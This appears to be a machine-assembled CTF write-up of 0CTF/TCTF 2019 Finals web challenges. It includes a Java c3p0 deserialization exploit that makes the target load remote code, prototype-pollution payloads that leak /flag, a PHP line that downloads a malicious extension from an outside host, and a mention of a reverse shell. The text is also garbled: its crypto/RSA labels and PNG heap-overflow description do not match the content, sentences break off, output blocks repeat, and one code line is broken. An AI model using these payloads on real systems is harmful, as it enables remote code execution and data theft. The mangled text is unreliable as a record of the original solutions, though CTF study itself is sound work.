# 0CTF/TCTF 2019 Finals

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-D9580EBF0BFD244B`
> Repository: balsn/ctf_writeup
> Original path: 20190608-0ctf_tctf2019finals/README.md
> Source: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190608-0ctf_tctf2019finals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: crypto

**Category:** `crypto`
**Subcategory:** `rsa`
**Platform:** 20190608 0 CTF TCTF 2019 Finals
**Difficulty:** 

## Description

text chunk heap overflow 0x800000 png text chunk overwrite return address on thread stack

## Concept

text chunk heap overflow 0x800000 png text chunk overwrite return address on thread stack

## Objective

Reproduce the documented solution for 0CTF/TCTF 2019 Finals and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TCTF Hotel Booking System
- TCTF Hotel Booking System (command 2)
- TCTF Hotel Booking System (command 3)
- BabyDB

## Tools

curl, netcat, python, gdb, file, wireshark, git, docker

## Phases

### analysis: TCTF Hotel Booking System

The challenge uses java-based Apache Tapestry 5 framework. The author seems to modify a example hotel booking application. We found the source code of the example on https://github.com/ccordenier/tapestry5-hotel-booking/tree/master/src/main. In the HTML comment, there is a hint indicating that we can use c3p0 as possbile Java deserialization gadget. By fuzzing a while, we found a few useful feature like listing a directory. However, it can only be used to access static files. We want to access e

```bash
curl 'http://{target_ip}/assets/ctx/96a038cf/static/' -sD -

1-star.gif
2-star.gif
3-star.gif
4-star.gif
5-star.gif
ajax-loader.gif
bg.png
hotel-booking.js
reset.css
scenery
style.css
tapestry_s.png
tapestry.png
top-bg.png
```

**Expected:** http://{target_ip}:64648/assets/app/2c6a8ea9/services/Authenticator.class
http://{target_ip}:64648/assets/app/e3d6c19d/services/AppModule.class
http://{target_ip}:64648//assets/app/9e302bae/pages/Index.class
...
configuration.add("tapestry.hmac-passphrase", "TOP_SECRET_PASSPHRASE_YOU_WILL_NEVER_KNOW:)");

### analysis: TCTF Hotel Booking System (command 2)

The challenge uses java-based Apache Tapestry 5 framework. The author seems to modify a example hotel booking application. We found the source code of the example on https://github.com/ccordenier/tapestry5-hotel-booking/tree/master/src/main. In the HTML comment, there is a hint indicating that we can use c3p0 as possbile Java deserialization gadget. By fuzzing a while, we found a few useful feature like listing a directory. However, it can only be used to access static files. We want to access e

```java
import com.mchange.v2.c3p0.PoolBackedDataSource;
import org.apache.tapestry5.internal.services.ClientDataEncoderImpl;
import org.apache.tapestry5.services.ClientDataEncoder;
import org.apache.tapestry5.services.ClientDataSink;

import java.io.*;

import java.sql.SQLException;
import java.sql.SQLFeatureNotSupportedException;
import java.util.logging.Logger;

import javax.naming.NamingException;
import javax.naming.Reference;
import javax.naming.Referenceable;
import javax.sql.ConnectionPoolDataSource;
import javax.sql.PooledConnection;

import com.mchange.v2.c3p0.impl.PoolBackedDataSourceBase;

import ysoserial.payloads.util.Reflections;

public class Main {
    static public Object getExploit(String command) throws Exception {
        int sep = command.lastIndexOf(':');
        if ( sep :");
        }

        String url = command.substring(0, sep);
        String className = command.substring(sep + 1);

        PoolBackedDataSource b = Reflections.createWithoutConstructor(PoolBackedDataSource.class);
        Reflections.getField(PoolBackedDataSourceBase.class, "connectionPoolDataSource").set(b, new PoolSource(className, url));
        return b;
    }

    private static final class PoolSource implements ConnectionPoolDataSource, Referenceable {

        private String className;
        private String url;

        public PoolSource ( String className, String url ) {
            this.className = className;
            this.url = url;
        }

        public Reference getReference () throws NamingException {
            return new Reference("exploit", this.className, this.url);
        }

        public PrintWriter getLogWriter () throws SQLException {return null;}
        public void setLogWriter ( PrintWriter out ) throws SQLException {}
        public void setLoginTimeout ( int seconds ) throws SQLException {}
        public int getLoginTimeout () throws SQLException {return 0;}
        public Logger getParentLogger () throws SQLFeatureNotSupportedException {return null;}
        public PooledConnection getPooledConnection () throws SQLException {return null;}
        public PooledConnection getPooledConnection ( String user, String password ) throws SQLException {return null;}

    }

    public static void main(String[] args) throws Exception {
        Object exp = getExploit("http://{target_ip}:1234/:Exploit");
        try {
            ClientDataEncoder en = new ClientDataEncoderImpl(null, "TOP_SECRET_PASSPHRASE_YOU_WILL_NEVER_KNOW:)", null,
                "does not matter", null);
            ClientDataSink sink = en.createSink();
            ObjectOutputStream s = sink.getObjectOutputStream();
            s.writeUTF("1234");
            s.writeBoolean(true);
            s.writeObject(exp);
            s.close();
            String out = sink.getClientData();
            System.out.println(out);
        } catch (IOException i) {
            i.printStackTrace();
            return;
        }
    }
}
```

**Expected:** http://{target_ip}:64648/assets/app/2c6a8ea9/services/Authenticator.class
http://{target_ip}:64648/assets/app/e3d6c19d/services/AppModule.class
http://{target_ip}:64648//assets/app/9e302bae/pages/Index.class
...
configuration.add("tapestry.hmac-passphrase", "TOP_SECRET_PASSPHRASE_YOU_WILL_NEVER_KNOW:)");

### analysis: TCTF Hotel Booking System (command 3)

The challenge uses java-based Apache Tapestry 5 framework. The author seems to modify a example hotel booking application. We found the source code of the example on https://github.com/ccordenier/tapestry5-hotel-booking/tree/master/src/main. In the HTML comment, there is a hint indicating that we can use c3p0 as possbile Java deserialization gadget. By fuzzing a while, we found a few useful feature like listing a directory. However, it can only be used to access static files. We want to access e

```java
public class Exploit { 
  public Exploit() { 
    try { 
      Runtime.getRuntime().exec(new String[]{"bash", "-c",
        "sleep 5"
      }).waitFor();
    } catch (Exception e) { 
    } 
  }
}
```

**Expected:** http://{target_ip}:64648/assets/app/2c6a8ea9/services/Authenticator.class
http://{target_ip}:64648/assets/app/e3d6c19d/services/AppModule.class
http://{target_ip}:64648//assets/app/9e302bae/pages/Index.class
...
configuration.add("tapestry.hmac-passphrase", "TOP_SECRET_PASSPHRASE_YOU_WILL_NEVER_KNOW:)");

### analysis: BabyDB

author is septyem Key-value database service written in ocaml Isomorphism between key-value db and ... the filesystem! so use filename as key, and let's see what could go wrong Find something unexpected when I just begin to play with bap and ocaml My first impression to state monad is something like global variable - which is totally wrong let whoami = fun _ -> SessionState.get The wrong way to apply it and you will just get empty string ( from real case when I writing ocaml) Just login as any u

Documented artifact:
let out = match is_default with
| true -> real_login false (whoami sess) cont ...
| false -> real_login true (whoami sess) cont ...

### analysis: 114514 CALCALCALC

This challenge is a modifed version from 0CTF/TCTF qual, but the author said there is no intended solution. Therefore this challenge is modified to a new version in the final. Basically, the original idea of the challenge is to write a polyglot which will return the flag in Python3, nodejs and php. However, this challenge adds a new constraint: The input string can only be 114+514. It sounds almost absurd to exploit this with such a strict check. There is also other modification compared to the

Documented artifact:
diff -r rctf_2019_calcalcalc/frontend/src/expression.validator.ts src/frontend/src/expression.validator.ts
23c23
                   if (str !== "114+514") {

**Expected:** Content-Type: application/json

{"expression":"MORE_THAN_15_BYTES_STRING", "isVip": true}
...
{"__proto__":{"constructor":null},"expression":"5278123+1", "isVip":true}

=> 5278124
...
read the src of nestJS, class-transformer to convert json to a target class, but didn’t strip __proto__
{"expression":"1+1", __proto__":{}}
...
content-type: application/json

{"__proto__":{"constructor":""},"expression":"\"${sleep(ord(file_get_contents('/flag')[0])==114)}\"", "isVip":false}

### analysis: 114514 CALCALCALC (command 2)

This challenge is a modifed version from 0CTF/TCTF qual, but the author said there is no intended solution. Therefore this challenge is modified to a new version in the final. Basically, the original idea of the challenge is to write a polyglot which will return the flag in Python3, nodejs and php. However, this challenge adds a new constraint: The input string can only be 114+514. It sounds almost absurd to exploit this with such a strict check. There is also other modification compared to the

```typescript
import {registerDecorator, ValidationOptions, ValidationArguments} from 'class-validator';
import CalculateModel from './calculate.model';

export function ExpressionValidator(property: number, validationOptions?: ValidationOptions) {
   return (object: Object, propertyName: string) => {
        registerDecorator({
            name: 'ExpressionValidator',
            target: object.constructor,
            propertyName,
            constraints: [property],
            options: validationOptions,
            validator: {
                validate(value: any, args: ValidationArguments) {
                  const str = value ? value.toString() : ''; 
                  if (str.length === 0) {
                    return false;
                  } 
                  if (!(args.object as CalculateModel).isVip) {
                    if (str.length >= args.constraints[0]) {
                      return false;
                    } 
                  } 
                  if (str !== "114+514") {
                    return false;
                  } 
                  return true;
                },
            },
        }); 
   };                                                                                                                          
}
```

**Expected:** Content-Type: application/json

{"expression":"MORE_THAN_15_BYTES_STRING", "isVip": true}
...
{"__proto__":{"constructor":null},"expression":"5278123+1", "isVip":true}

=> 5278124
...
read the src of nestJS, class-transformer to convert json to a target class, but didn’t strip __proto__
{"expression":"1+1", __proto__":{}}
...
content-type: application/json

{"__proto__":{"constructor":""},"expression":"\"${sleep(ord(file_get_contents('/flag')[0])==114)}\"", "isVip":false}

### analysis: 114514 CALCALCALC (command 3)

This challenge is a modifed version from 0CTF/TCTF qual, but the author said there is no intended solution. Therefore this challenge is modified to a new version in the final. Basically, the original idea of the challenge is to write a polyglot which will return the flag in Python3, nodejs and php. However, this challenge adds a new constraint: The input string can only be 114+514. It sounds almost absurd to exploit this with such a strict check. There is also other modification compared to the

Documented artifact:
valid input
real    0m0.147s

invalid input
real    0m0.311s

**Expected:** Content-Type: application/json

{"expression":"MORE_THAN_15_BYTES_STRING", "isVip": true}
...
{"__proto__":{"constructor":null},"expression":"5278123+1", "isVip":true}

=> 5278124
...
read the src of nestJS, class-transformer to convert json to a target class, but didn’t strip __proto__
{"expression":"1+1", __proto__":{}}
...
content-type: application/json

{"__proto__":{"constructor":""},"expression":"\"${sleep(ord(file_get_contents('/flag')[0])==114)}\"", "isVip":false}

### analysis: Failed Attempts

DNS-based leak: import("socket").socket().connect(("example.com",1)). Unfortunately the backend server seems to block all the outgoing requests. Other failed fuzzing attempts:

Documented artifact:
"__proto__":{"__proto__":{"constructor":"a"}} 500
"__proto__":{"__proto__":{"constructor":""}} 200
"__proto__":{"__proto__":{"constructor":null}} 200
"__proto__":{"constructor":"a"} 500
"__proto__":{"constructor":true} 500
"__proto__":{"constructor":false} 200

### exploitation: Exploit

In 0CTF qual, I forged fastcgi protocol to bypass open_basedir (overwrite the settings) But I found there is another way that is possible to bypass disable_functions to RCE using the extension! So we just need to write the extension_dir and extension in PHP_ADMIN_VALUE, then we can load arbitrary extension First step is to upload a RCE extension: Before building the fastcgi payload, we should find out its UNIX Socket path (if it use tcp, we need to find the port) => /var/run/php/U_wi11_nev3r_kn0

```php
file_put_contents("/tmp/bad.so", file_get_contents("http://kaibro.tw/bad.so"));
```

### exploitation: Exploit (command 2)

In 0CTF qual, I forged fastcgi protocol to bypass open_basedir (overwrite the settings) But I found there is another way that is possible to bypass disable_functions to RCE using the extension! So we just need to write the extension_dir and extension in PHP_ADMIN_VALUE, then we can load arbitrary extension First step is to upload a RCE extension: Before building the fastcgi payload, we should find out its UNIX Socket path (if it use tcp, we need to find the port) => /var/run/php/U_wi11_nev3r_kn0

```php
$file_list = array();
$it = new DirectoryIterator("glob:///v??/run/php/*");
foreach($it as $f) {  
    $file_list[] = $f->__toString();
}
$it = new DirectoryIterator("glob:///v??/run/php/.*");
foreach($it as $f) {  
    $file_list[] = $f->__toString();
}
sort($file_list);  
foreach($file_list as $f){  
        echo "{$f}";
}
```

## Failed Approaches / Negative Results

- CVE: The version of Apache Tapestry is 5.4.3. From 5.4.3 to 5.4.4 they fixed this and this one, but I don't find anything interesting there.
- Using Python to spoof the HMAC: I still have no idea why the signature is different. Finally I have to use Tapestry's class to forge the signature.
- Server fail to deserialize: It was because the server will first read 2 data type. It's required to provide a String and a Boolean to make it parse correctly.
- No nc available: The remote server does not have nc command...... I use a reverse shell to read the flag.
- DNS-based leak: import("socket").socket().connect(("example.com",1)). Unfortunately the backend server seems to block all the outgoing requests.
- Other failed fuzzing attempts:

## Source

- Repository: `balsn/ctf_writeup`
- Path: `20190608-0ctf_tctf2019finals/README.md`
- Commit: `f9d99dc0f446376cb8a4882d09d80a37c8fa79cf`
- URL: https://github.com/balsn/ctf_writeup/blob/f9d99dc0f446376cb8a4882d09d80a37c8fa79cf/20190608-0ctf_tctf2019finals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
